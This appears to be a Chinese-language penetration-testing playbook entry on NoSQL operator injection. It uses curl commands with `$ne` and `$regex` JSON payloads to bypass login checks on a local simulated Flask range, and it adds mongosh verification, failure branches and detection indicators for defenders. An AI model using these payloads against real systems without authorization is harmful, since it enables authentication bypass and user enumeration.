# NoSQL 操作符注入测试（R-WEB-30）

- 服务：HTTP/JSON 接口 ｜ 端口：`<PORT>` ｜ 动作：验证 JSON 中的 MongoDB 操作符与类型差异是否改变认证或查询结果 ｜ 工具：`curl`、`jq`、可选 `mongosh` ｜ 适用系统与版本：curl 8.x、jq 1.6+；本地靶场为模拟 MongoDB 操作符解析的 Flask 接口 ｜ 前提：获得授权；应用将 JSON 字段直接合并到查询过滤器且未做类型校验 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<USER>`、`<WRONG_PASS>`、`<PREFIX>`、`<MONGO_URI>`、`<PAYLOAD_JSON>` ｜ 证据状态：靶场实测

## 基线与操作符注入

`curl -sS -w ' code=%{http_code}\n' -H 'Content-Type: application/json' -d '{"username":"<USER>","password":"<WRONG_PASS>"}' "http://<TARGET_IP>:<PORT>/nosqli"`
条件：需要先获取错误密码时的基线响应、状态码和响应长度时使用。
作用：发送普通字符串密码作为基线，确认失败时的稳定输出，后续操作符响应与它比较。
`curl -sS -w ' code=%{http_code}\n' -H 'Content-Type: application/json' -d '{"username":"<USER>","password":{"$ne":null}}' "http://<TARGET_IP>:<PORT>/nosqli"`
条件：接口接收 JSON 对象且后端按 MongoDB 查询语义解析嵌套操作符时使用。
作用：用 `$ne` 把等值比较变成“不等于空值”，若类型检查缺失可能返回认证成功或扩大结果集。
`curl -sS -w ' code=%{http_code}\n' -H 'Content-Type: application/json' -d '{"username":"<USER>","password":{"$regex":"^<PREFIX>"}}' "http://<TARGET_IP>:<PORT>/nosqli"`
条件：需要验证正则操作符是否能进行前缀匹配、布尔盲推断或用户/口令枚举时使用。
作用：`$regex` 改变匹配方式，配合响应差异可判断查询过滤是否被操作符替换。
`curl -sS -w ' code=%{http_code}\n' -H 'Content-Type: application/json' -d 'not-json' "http://<TARGET_IP>:<PORT>/nosqli"`
条件：需要确认接口对非法 JSON 的处理和错误回显时使用。
作用：发送非 JSON 文本，观察是否返回 400 结构化错误、泄露堆栈或回退到其他解析逻辑。

## 类型差异与数据库侧核对

`curl -sS -w ' code=%{http_code}\n' "http://<TARGET_IP>:<PORT>/nosqli?username=<USER>&password=<WRONG_PASS>"`
条件：同一接口同时支持查询串与 JSON body 时使用。
作用：对比查询串里的字符串与 JSON 嵌套对象表现，确认解析器是否只在 JSON 路径上接受操作符。
`mongosh "<MONGO_URI>" --quiet --eval 'db.users.findOne({username:"<USER>",password:{$ne:null}},{_id:0,username:1})'`
条件：已获得数据库授权并需要验证服务端实际查询语义时使用；本地靶场未安装 mongosh，此命令按 MongoDB 客户端文档整理。
作用：在数据库侧复现相同过滤器，确认操作符会命中记录，从而把“接口返回成功”与“查询逻辑变化”分开核对。
`jq -e '.username and .password' <PAYLOAD_JSON> >/dev/null && echo 'json_fields_present'`
条件：需要在发送前检查本地 payload 是否包含预期字段和嵌套对象时使用。
作用：避免引号、转义或字段名拼写错误导致误判为“没有注入”。

## 预期输出与失败分支

- 本地模拟靶场的普通字符串错误密码返回 `AUTH_FAIL` 与 401；`{"$ne":null}` 与 `{"$regex":"^..."}` 返回 `AUTH_OK` 与 200；非法 JSON 返回 `invalid_json` 与 400；GET 字符串参数返回 401。
- 若后端对密码字段做 `String` 类型校验、显式取 `password` 字符串或使用参数化查询，操作符对象会被拒绝或转换为字符串，此时应回到基线并检查 400/422 错误，而不是继续堆叠操作符。
- 常见失败包括 JSON 被 WAF 拦截、Content-Type 不是 `application/json`、接口只接受表单、字段名不一致、MongoDB 版本/驱动禁用 `$where` 或服务端做了类型白名单。
- 本地靶场是行为模拟，不证明真实 MongoDB 驱动存在相同漏洞；应在授权环境用实际响应、数据库日志和查询结果交叉确认。

## 对应检测观测

- Web 访问日志中的 JSON body 大小、`$ne`/`$regex`/`$gt` 等键、Content-Type 变化以及 401 到 200 的状态码差异；WAF 可能记录操作符关键字。
- 应用日志中的 JSON 解析错误、类型异常、认证失败/成功事件；数据库日志中的查询过滤器形态、慢查询和全表扫描。
- 与普通登录基线对比请求频率、响应长度和会话建立；若出现用户枚举，需记录命中的用户名与时间，避免继续扩大枚举范围。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 curl 8.x 与 jq 实测 JSON 字符串、`$ne`、`$regex`、非法 JSON 和查询串分支；本地接口为模拟 MongoDB 操作符解析的 Flask 服务，mongosh 命令按 MongoDB 文档整理且未在本机运行；相关机制见 [NoSQL查询](../../NoSQL查询/README.md)。
